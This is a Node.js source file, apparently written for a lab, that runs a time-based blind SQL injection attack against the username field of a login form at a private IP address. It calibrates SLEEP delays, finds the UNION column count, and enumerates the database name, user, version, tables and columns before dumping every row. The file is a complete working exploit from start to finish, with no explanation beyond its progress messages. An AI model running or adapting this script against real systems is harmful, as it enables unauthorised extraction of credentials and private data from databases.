
const url = "http://10.10.0.62/";

const Credentials = {
    username: "visitante",
    password: "visitante123"
};

const colors = {
    reset: "\x1b[0m",
    green: "\x1b[32m",
    blue: "\x1b[36m",
    yellow: "\x1b[33m",
    red: "\x1b[31m",
    gray: "\x1b[90m",
    bold: "\x1b[1m"
};

const paint = (color, text) => colors[color] + text + colors.reset;

const UI = {
    divider() {
        console.log(paint("gray", "─".repeat(58)));
    },

    header() {
        console.log();
        this.divider();
        console.log(paint("blue", "  SQLiBLIND  /  TIME-BASED SQL INJECTION"));
        this.divider();
        console.log();
    },

    info(label, value) {
        console.log(
            paint("blue", "[*]") +
            ` ${label.padEnd(20)} ${value}`
        );
    },

    success(label, value) {
        console.log(
            paint("green", "[+]") +
            ` ${label.padEnd(20)} ${value}`
        );
    },

    progress(message) {
        console.log(
            paint("yellow", "[*]") + ` ${message}`
        );
    },

    section(number, title) {
        console.log();
        this.divider();
        console.log(
            paint("bold", `  ${number} / ${title}`)
        );
        this.divider();
        console.log();
    },

    error(message) {
        console.log(
            paint("red", "[-]") + ` ${message}`
        );
    }
};

let totalRequests = 0;

const PrintablesCharacter = "0123456789ABCDEF";
const Character = "123456789";
const TempoSleep = 1.5;
const MaximoBytes = 4096;
const MaximoItens = 1000;
const TempoLimiteHTTP = 15000;
const IntervaloRecalibracao = 150;

let limiteLatencia = 0;
let diferencaLatencia = 0;
let totalTestes = 0;
let PrefixoCalibrado = "";

async function RequestPOST(url, body) {

    const serializeCredentials = new URLSearchParams(body);

    totalRequests++;

    const req = await fetch(url, {
        method: "POST",
        headers: {
            "Content-Type": "application/x-www-form-urlencoded"
        },
        body: serializeCredentials,
        signal: AbortSignal.timeout(TempoLimiteHTTP)
    });

    return {
        statuscode: req.status,
        body: await req.text(),
        credentials: serializeCredentials.toString()
    };
}

async function medirRequisicao(payload) {

    const credentials = { ...Credentials };

    credentials.username = payload;

    const inicio = performance.now();

    const requested = await RequestPOST(url, credentials);

    return {
        statuscode: requested.statuscode,
        body: requested.body,
        latencia: performance.now() - inicio,
        payload
    };
}

function mediana(numbers) {

    const ordenados = [...numbers].sort((a, b) => a - b);

    return ordenados[Math.floor(ordenados.length / 2)];
}

async function calibrarLatencia(object) {

    const latenciasFalsas = [];
    const latenciasVerdadeiras = [];

    for (let tentativa = 0; tentativa < 4; tentativa++) {

        const falso = await medirRequisicao(
            object + `IF(1=0,SLEEP(${TempoSleep}),NULL) -- -`
        );

        const verdadeiro = await medirRequisicao(
            object + `IF(1=1,SLEEP(${TempoSleep}),NULL) -- -`
        );

        if (falso.statuscode >= 400 || verdadeiro.statuscode >= 400) {
            throw new Error(
                "Não foi possível calibrar o servidor. Verifique a sintaxe e a resposta HTTP."
            );
        }

        latenciasFalsas.push(falso.latencia);
        latenciasVerdadeiras.push(verdadeiro.latencia);
    }

    const base = mediana(latenciasFalsas);
    const verdadeiro = mediana(latenciasVerdadeiras);
    const atraso = verdadeiro - base;

    if (atraso < TempoSleep * 700) {
        throw new Error(
            `Canal temporal instável: falso ${base.toFixed(0)}ms, verdadeiro ${verdadeiro.toFixed(0)}ms.`
        );
    }

    limiteLatencia = base + atraso * 0.50;
    diferencaLatencia = atraso;
    PrefixoCalibrado = object;
    totalTestes = 0;
}

async function verificarCondicao(object, condicao) {

    if (
        !limiteLatencia ||
        PrefixoCalibrado !== object ||
        totalTestes >= IntervaloRecalibracao
    ) {
        await calibrarLatencia(object);
    }

    totalTestes++;

    const payload =
        object +
        `IF((${condicao}),SLEEP(${TempoSleep}),NULL) -- -`;

    for (let rodada = 0; rodada < 2; rodada++) {

        const medidas = [];

        for (let tentativa = 0; tentativa < 2; tentativa++) {

            const resposta = await medirRequisicao(payload);

            if (resposta.statuscode >= 400) {
                throw new Error(
                    `Erro na consulta SQL (HTTP ${resposta.statuscode}).`
                );
            }

            medidas.push(resposta.latencia);
        }

        const votos = medidas.map(
            latencia => latencia >= limiteLatencia
        );

        const margem = diferencaLatencia * 0.12;

        if (
            votos[0] === votos[1] &&
            medidas.every(
                latencia =>
                    Math.abs(latencia - limiteLatencia) >= margem
            )
        ) {
            return votos[0];
        }

        for (let tentativa = 0; tentativa < 3; tentativa++) {

            const resposta = await medirRequisicao(payload);

            if (resposta.statuscode >= 400) {
                throw new Error(
                    `Erro na confirmação SQL (HTTP ${resposta.statuscode}).`
                );
            }

            medidas.push(resposta.latencia);
        }

        const verdadeiros = medidas.filter(
            latencia => latencia >= limiteLatencia
        ).length;

        if (verdadeiros <= 1 || verdadeiros >= 4) {
            return verdadeiros >= 4;
        }

        if (rodada === 0) {
            await calibrarLatencia(object);
        } else {
            throw new Error(
                "Medição de latência inconclusiva após recalibração. Verifique a estabilidade do laboratório."
            );
        }
    }
}

async function lerNumero(
    object,
    expressao,
    maximo = MaximoItens
) {

    for (let tentativa = 0; tentativa < 3; tentativa++) {

        let inferior = 0;
        let superior = maximo + 1;

        while (inferior + 1 < superior) {

            const meio = Math.floor(
                (inferior + superior) / 2
            );

            if (
                await verificarCondicao(
                    object,
                    `(${expressao}) >= ${meio}`
                )
            ) {
                inferior = meio;
            } else {
                superior = meio;
            }
        }

        if (
            await verificarCondicao(
                object,
                `(${expressao}) = ${inferior}`
            )
        ) {
            return inferior;
        }

        if (tentativa < 2) {
            await calibrarLatencia(object);
        }
    }

    throw new Error(
        `Não foi possível confirmar o valor numérico de: ${expressao}. Confira a resposta e a latência do MariaDB.`
    );
}

async function lerTexto(object, expressao) {

    if (
        await verificarCondicao(
            object,
            `((${expressao}) IS NULL)`
        )
    ) {
        return null;
    }

    const valorHex =
        `HEX(CAST((${expressao}) AS BINARY))`;

    const comprimento = await lerNumero(
        object,
        `LENGTH(${valorHex})`,
        MaximoBytes * 2
    );

    let resultadoHex = "";

    for (let number = 1; number <= comprimento; number++) {

        let encontrou = false;

        for (const percorrer of PrintablesCharacter) {

            const condicao =
                `ORD(SUBSTRING(${valorHex},${number},1))=${percorrer.charCodeAt(0)}`;

            if (await verificarCondicao(object, condicao)) {

                resultadoHex += percorrer;
                encontrou = true;

                break;
            }
        }

        if (!encontrou) {
            throw new Error(
                `Não foi possível recuperar o caractere hexadecimal da posição ${number}.`
            );
        }
    }

    const verificacao =
        `BINARY ${valorHex}=BINARY '${resultadoHex}'`;

    if (!await verificarCondicao(object, verificacao)) {

        await calibrarLatencia(object);

        if (!await verificarCondicao(object, verificacao)) {
            throw new Error(
                "O valor recuperado não passou na verificação de integridade."
            );
        }
    }

    const buffer = Buffer.from(resultadoHex, "hex");

    try {
        return new TextDecoder(
            "utf-8",
            { fatal: true }
        ).decode(buffer);
    } catch {
        return "0x" + resultadoHex;
    }
}

function sqlLiteral(value) {

    return "0x" +
        Buffer.from(
            String(value),
            "utf8"
        ).toString("hex");
}

function sqlIdentificador(value) {

    return "`" +
        String(value).replace(/`/g, "``") +
        "`";
}

async function querycolumns() {

    let NumeroColunas = "";
    let PayloadInteiro = "";
    let PrefixoConcatenado = "";

    const lista = [];

    for (const percorrer of Character) {

        let credentialsfor1 = { ...Credentials };

        lista.push(percorrer);

        const result = lista.join(",");

        credentialsfor1.username =
            credentialsfor1.username +
            "'UNION SELECT " +
            result +
            "," +
            `IF(7=7,SLEEP(${TempoSleep}),NULL) -- -`;

        const inicio = performance.now();

        const requested = await RequestPOST(
            url,
            credentialsfor1
        );

        const latencia = performance.now() - inicio;

        if (
            requested.statuscode >= 400 ||
            latencia < TempoSleep * 650
        ) {
            continue;
        }

        const mensagem =
            credentialsfor1.username.indexOf("IF");

        PrefixoConcatenado =
            credentialsfor1.username.slice(0, mensagem);

        const falso = await medirRequisicao(
            PrefixoConcatenado +
            `IF(7=8,SLEEP(${TempoSleep}),NULL) -- -`
        );

        if (
            falso.statuscode >= 400 ||
            latencia - falso.latencia < TempoSleep * 600
        ) {
            continue;
        }

        const verdadeiroConfirmado =
            await medirRequisicao(credentialsfor1.username);

        const falsoConfirmado = await medirRequisicao(
            PrefixoConcatenado +
            `IF(7=8,SLEEP(${TempoSleep}),NULL) -- -`
        );

        if (
            verdadeiroConfirmado.statuscode >= 400 ||
            falsoConfirmado.statuscode >= 400 ||
            verdadeiroConfirmado.latencia -
            falsoConfirmado.latencia < TempoSleep * 600
        ) {
            continue;
        }

        NumeroColunas = String(lista.length + 1);
        PayloadInteiro = credentialsfor1.username;

        await calibrarLatencia(PrefixoConcatenado);

        return {
            columnNumber: Number(NumeroColunas),
            time: latencia.toFixed(0) + " ms",
            prefix: PrefixoConcatenado,
            payload: PayloadInteiro
        };
    }

    throw new Error(
        "Não foi possível identificar as colunas da consulta UNION."
    );
}

async function database(object) {

    let namedb = await lerTexto(
        object,
        "SELECT DATABASE()"
    );

    return {
        dbname: namedb,
        time: "Verificado",
        prefix: object
    };
}

async function Usuario(object) {

    let nameuser = await lerTexto(
        object,
        "SELECT USER()"
    );

    return {
        dbuser: nameuser,
        time: "Verificado",
        prefix: object
    };
}

async function Versao(object) {

    let version = await lerTexto(
        object,
        "SELECT VERSION()"
    );

    return {
        dbversion: version,
        time: "Verificado",
        prefix: object
    };
}

async function Tables(object, dbname) {

    let tables = "";
    const allTables = [];

    const filtro =
        `BINARY TABLE_SCHEMA = ${sqlLiteral(dbname)}`;

    const quantidade = await lerNumero(
        object,
        `SELECT COUNT(*) FROM INFORMATION_SCHEMA.TABLES WHERE ${filtro}`
    );

    for (let Offset = 0; Offset < quantidade; Offset++) {

        const expressao =
            `SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES WHERE ${filtro} ORDER BY TABLE_NAME LIMIT 1 OFFSET ${Offset}`;

        const tabela = await lerTexto(
            object,
            expressao
        );

        if (tabela === null || tabela === "") {
            throw new Error(
                `Nome de tabela inválido na posição ${Offset}.`
            );
        }

        allTables.push(tabela);
    }

    tables = allTables[0] ?? "";

    return {
        tables,
        allTables,
        time: "Verificado",
        prefix: object
    };
}

async function Columns(object, tablename, dbname) {

    let columns = [];
    let ColumnsCharacter = "";

    const filtro =
        `BINARY TABLE_NAME = ${sqlLiteral(tablename)} AND BINARY TABLE_SCHEMA = ${sqlLiteral(dbname)}`;

    const quantidade = await lerNumero(
        object,
        `SELECT COUNT(*) FROM INFORMATION_SCHEMA.COLUMNS WHERE ${filtro}`
    );

    for (
        let columnNumber = 0;
        columnNumber < quantidade;
        columnNumber++
    ) {

        ColumnsCharacter = "";

        const expressao =
            `SELECT COLUMN_NAME FROM INFORMATION_SCHEMA.COLUMNS WHERE ${filtro} ORDER BY ORDINAL_POSITION LIMIT 1 OFFSET ${columnNumber}`;

        ColumnsCharacter = await lerTexto(
            object,
            expressao
        );

        if (
            ColumnsCharacter === null ||
            ColumnsCharacter === ""
        ) {
            throw new Error(
                `Nome de coluna inválido na posição ${columnNumber}.`
            );
        }

        columns.push(ColumnsCharacter);
    }

    return {
        columns,
        time: "Verificado",
        prefix: object
    };
}

async function Allinfos(
    object,
    columnname,
    tablename,
    dbname
) {

    let info = [];
    let infoCharacter = "";

    const tabela =
        sqlIdentificador(dbname) +
        "." +
        sqlIdentificador(tablename);

    const quantidade = await lerNumero(
        object,
        `SELECT COUNT(*) FROM ${tabela}`
    );

    for (let Offset = 0; Offset < quantidade; Offset++) {

        infoCharacter = "";

        const expressao =
            `SELECT ${sqlIdentificador(columnname)} FROM ${tabela} ORDER BY ${sqlIdentificador("id")} LIMIT 1 OFFSET ${Offset}`;

        infoCharacter = await lerTexto(
            object,
            expressao
        );

        info.push(infoCharacter);
    }

    return {
        info,
        time: "Verificado",
        prefix: object
    };
}

async function main() {

    const inicio = performance.now();

    UI.header();

    UI.info("Target:", url);
    UI.info("Método:", "POST");
    UI.info("Técnica:", "Time-Based Blind SQLi");

    try {

        UI.section("01", "ENUMERAÇÃO");

        UI.progress("Analisando estrutura da consulta...");

        const CheckQueryColumns = await querycolumns();

        UI.success(
            "Colunas UNION:",
            CheckQueryColumns.columnNumber
        );

        UI.progress("Identificando banco de dados...");

        const CheckDatabase = await database(
            CheckQueryColumns.prefix
        );

        if (!CheckDatabase.dbname) {
            throw new Error(
                "Não foi possível identificar o banco de dados."
            );
        }

        UI.success(
            "Banco:",
            CheckDatabase.dbname
        );

        UI.progress("Identificando usuário...");

        const CheckUser = await Usuario(
            CheckQueryColumns.prefix
        );

        UI.success(
            "Usuário:",
            CheckUser.dbuser
        );

        UI.progress("Identificando versão...");

        const CheckVersion = await Versao(
            CheckQueryColumns.prefix
        );

        UI.success(
            "Versão:",
            CheckVersion.dbversion
        );

        UI.progress("Enumerando tabelas...");

        const CheckTables = await Tables(
            CheckQueryColumns.prefix,
            CheckDatabase.dbname
        );

        if (CheckTables.allTables.length === 0) {
            throw new Error(
                "Nenhuma tabela identificada no banco."
            );
        }

        UI.success(
            "Tabelas:",
            CheckTables.allTables.join(", ")
        );

        UI.section("02", "DADOS EXTRAÍDOS");

        let totalRegistros = 0;
        let totalColunas = 0;

        for (const tablename of CheckTables.allTables) {

            UI.progress(
                `Enumerando colunas de ${tablename}...`
            );

            const CheckColumns = await Columns(
                CheckQueryColumns.prefix,
                tablename,
                CheckDatabase.dbname
            );

            if (CheckColumns.columns.length === 0) {
                throw new Error(
                    `Nenhuma coluna encontrada na tabela ${tablename}.`
                );
            }

            UI.success(
                "Tabela:",
                tablename
            );

            UI.success(
                "Colunas:",
                CheckColumns.columns.join(", ")
            );

            totalColunas += CheckColumns.columns.length;

            const dadosPorColuna = {};

            for (const columnName of CheckColumns.columns) {

                UI.progress(
                    `Extraindo coluna: ${columnName}`
                );

                const resultado = await Allinfos(
                    CheckQueryColumns.prefix,
                    columnName,
                    tablename,
                    CheckDatabase.dbname
                );

                dadosPorColuna[columnName] = resultado.info;

                UI.success(
                    `${columnName}:`,
                    `${resultado.info.length} valores recuperados`
                );
            }

            const totalLinhas = Math.max(
                0,
                ...CheckColumns.columns.map(
                    nome => dadosPorColuna[nome].length
                )
            );

            if (
                CheckColumns.columns.some(
                    nome =>
                        dadosPorColuna[nome].length !== totalLinhas
                )
            ) {
                throw new Error(
                    "As colunas retornaram quantidades diferentes de linhas."
                );
            }

            const registros = [];

            for (let i = 0; i < totalLinhas; i++) {

                const registro = {};

                for (const columnName of CheckColumns.columns) {

                    registro[columnName] =
                        dadosPorColuna[columnName][i];
                }

                registros.push(registro);
            }

            console.log();

            if (registros.length > 0) {

                console.table(registros);

            } else {

                UI.progress("Tabela sem registros.");
            }

            UI.success(
                "Registros:",
                registros.length
            );

            totalRegistros += registros.length;
        }

        UI.section("03", "RESUMO DA EXECUÇÃO");

        const tempo = (
            (performance.now() - inicio) / 1000 
        ).toFixed(2);

        UI.success(
            "Banco:",
            CheckDatabase.dbname
        );

        UI.success(
            "Tabelas:",
            CheckTables.allTables.length
        );

        UI.success(
            "Colunas:",
            totalColunas
        );

        UI.success(
            "Registros:",
            totalRegistros
        );

        UI.success(
            "Requisições:",
            totalRequests
        );

        UI.success(
            "Tempo total:",
            `${tempo}s`
        );

        console.log();

        UI.success(
            "Status:",
            "Execução finalizada"
        );

    } catch (error) {

        UI.error(error.message);
        process.exitCode = 1;
    }

    console.log();
}

main();
